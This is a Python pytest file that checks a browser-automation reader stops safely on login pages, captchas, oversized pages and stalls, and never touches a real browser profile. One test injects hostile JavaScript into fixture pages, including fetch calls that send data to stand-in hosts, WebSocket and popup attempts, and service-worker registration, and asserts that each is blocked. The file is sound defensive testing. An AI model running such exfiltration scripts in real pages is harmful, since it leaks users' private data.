"""Hostile fixture HTML cannot widen a named read workflow."""

from __future__ import annotations

from datetime import UTC, datetime
from pathlib import Path

import anyio
import pytest
from playwright.async_api import Error, Locator
from tests.integration.workflow_support import describe_read

from pa.core.clock import VirtualClock
from pa.core.models import BrowserStop
from pa.core.results import PaError

T0 = datetime(2026, 10, 24, 10, tzinfo=UTC)
EDGE = Path(r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe")
EDGE_AVAILABLE = EDGE.exists()


@pytest.mark.anyio
@pytest.mark.parametrize(
    ("html", "stop"),
    [
        ('<form data-testid="login"><input type="password"></form>', BrowserStop.LOGIN_REQUIRED),
        ('<div data-testid="captcha">Synthetic challenge</div>', BrowserStop.CAPTCHA),
        ("<main>Unexpected layout</main>", BrowserStop.LAYOUT_CHANGED),
    ],
)
async def test_boundary_markers_stop_instead_of_returning_data(
    tmp_path: Path,
    html: str,
    stop: BrowserStop,
) -> None:
    from pa.browser.driver import FixtureBrowser

    if not EDGE_AVAILABLE:
        pytest.skip("installed Edge required")
    async with FixtureBrowser(tmp_path / "profile", VirtualClock(T0), fixture_html=html) as browser:
        result = await browser.read_leho()
    assert result.stop is stop and not result.items, describe_read(result, browser)


@pytest.mark.anyio
async def test_existing_nonfixture_profile_is_never_opened_or_modified(tmp_path: Path) -> None:
    from pa.browser.driver import FixtureBrowser

    folder = tmp_path / "real-profile"
    folder.mkdir()
    marker = folder / "private-session"
    marker.write_bytes(b"unchanged")
    with pytest.raises(PaError):
        async with FixtureBrowser(folder, VirtualClock(T0)) as browser:
            await browser.read_leho()
    assert marker.read_bytes() == b"unchanged" and list(folder.iterdir()) == [marker]


@pytest.mark.anyio
@pytest.mark.parametrize(
    "script",
    [
        "fetch('https://leho.fixture.invalid/courses?exfil=private')",
        "fetch('https://untrusted.invalid/leak')",
        "fetch('http://127.0.0.1:9462/private')",
        "location.replace('https://untrusted.invalid/redirect')",
        "window.open('https://untrusted.invalid/popup')",
        "new WebSocket('wss://untrusted.invalid/socket')",
        "navigator.serviceWorker.register('/service-worker.js')",
        "document.querySelector('a').click()",
        "document.body.appendChild(Object.assign(document.createElement('iframe'), "
        "{src:'https://leho.fixture.invalid/courses'}))",
    ],
)
async def test_real_browser_blocks_egress_navigation_and_download_paths(
    tmp_path: Path,
    script: str,
) -> None:
    from pa.browser.driver import FixtureBrowser

    if not EDGE_AVAILABLE:
        pytest.skip("installed Edge required")
    html = (
        '<main data-testid="leho-items"><p>Hostile synthetic page</p></main>'
        '<a download="fixture.txt" href="https://leho.fixture.invalid/download">download</a>'
        f"<script>{script}</script>"
    )
    async with FixtureBrowser(tmp_path / "profile", VirtualClock(T0), fixture_html=html) as browser:
        result = await browser.read_leho()
        # The hostile script's popup/WebSocket/service-worker attempt is asynchronous and can be
        # observed just after the read returns on a slow runner (hosted Windows CI, 26 Oct):
        # wait a bounded time for the real event instead of racing it. Nothing is inferred.
        for _ in range(50):
            if browser.boundary_events:
                break
            await anyio.sleep(0.1)
        audit = browser.boundary_events
    assert result.stop is not BrowserStop.COMPLETED and not result.items
    assert audit, "actual boundary activity must be observed, not inferred from settings"


@pytest.mark.anyio
async def test_huge_snapshot_stops_at_the_budget_boundary(tmp_path: Path) -> None:
    from pa.browser.driver import FixtureBrowser

    if not EDGE_AVAILABLE:
        pytest.skip("installed Edge required")
    html = '<main data-testid="leho-items"><p>' + "synthetic " * 2000 + "</p></main>"
    async with FixtureBrowser(tmp_path / "profile", VirtualClock(T0), fixture_html=html) as browser:
        result = await browser.read_leho()
    assert result.stop is BrowserStop.STEP_LIMIT and not result.snapshot, describe_read(
        result, browser
    )


def test_live_browser_smoke_reports_the_exact_blocked_operation() -> None:
    from pa.browser.driver import live_smoke_status

    result = live_smoke_status(VirtualClock(T0))
    assert result.stop is BrowserStop.SOURCE_UNAVAILABLE
    assert "live" in result.explanation.lower() and "egress" in result.explanation.lower()


@pytest.mark.anyio
async def test_accessibility_failure_uses_a_screenshot_checkpoint_then_stops(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from pa.browser.driver import FixtureBrowser

    if not EDGE_AVAILABLE:
        pytest.skip("installed Edge required")

    async def unavailable(*args: object, **kwargs: object) -> str:
        raise Error("synthetic accessibility unavailable")

    monkeypatch.setattr(Locator, "aria_snapshot", unavailable)
    async with FixtureBrowser(tmp_path / "profile", VirtualClock(T0)) as browser:
        result = await browser.read_leho()
    assert result.stop is BrowserStop.LAYOUT_CHANGED and not result.items, describe_read(
        result, browser
    )
    assert "screenshot" in result.explanation.lower()


@pytest.mark.anyio
async def test_workflow_time_cap_ends_a_stalled_browser_read(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from anyio import sleep

    from pa.browser import driver

    async def stalled(*args: object, **kwargs: object) -> None:
        await sleep(10)

    monkeypatch.setattr(driver, "_ACTIVE_TIMEOUT_SECONDS", 0.01)
    monkeypatch.setattr(driver.FixtureBrowser, "_read_page", stalled)
    async with driver.FixtureBrowser(tmp_path / "profile", VirtualClock(T0)) as browser:
        result = await browser.read_leho()
    assert result.stop is BrowserStop.STEP_LIMIT and not result.items
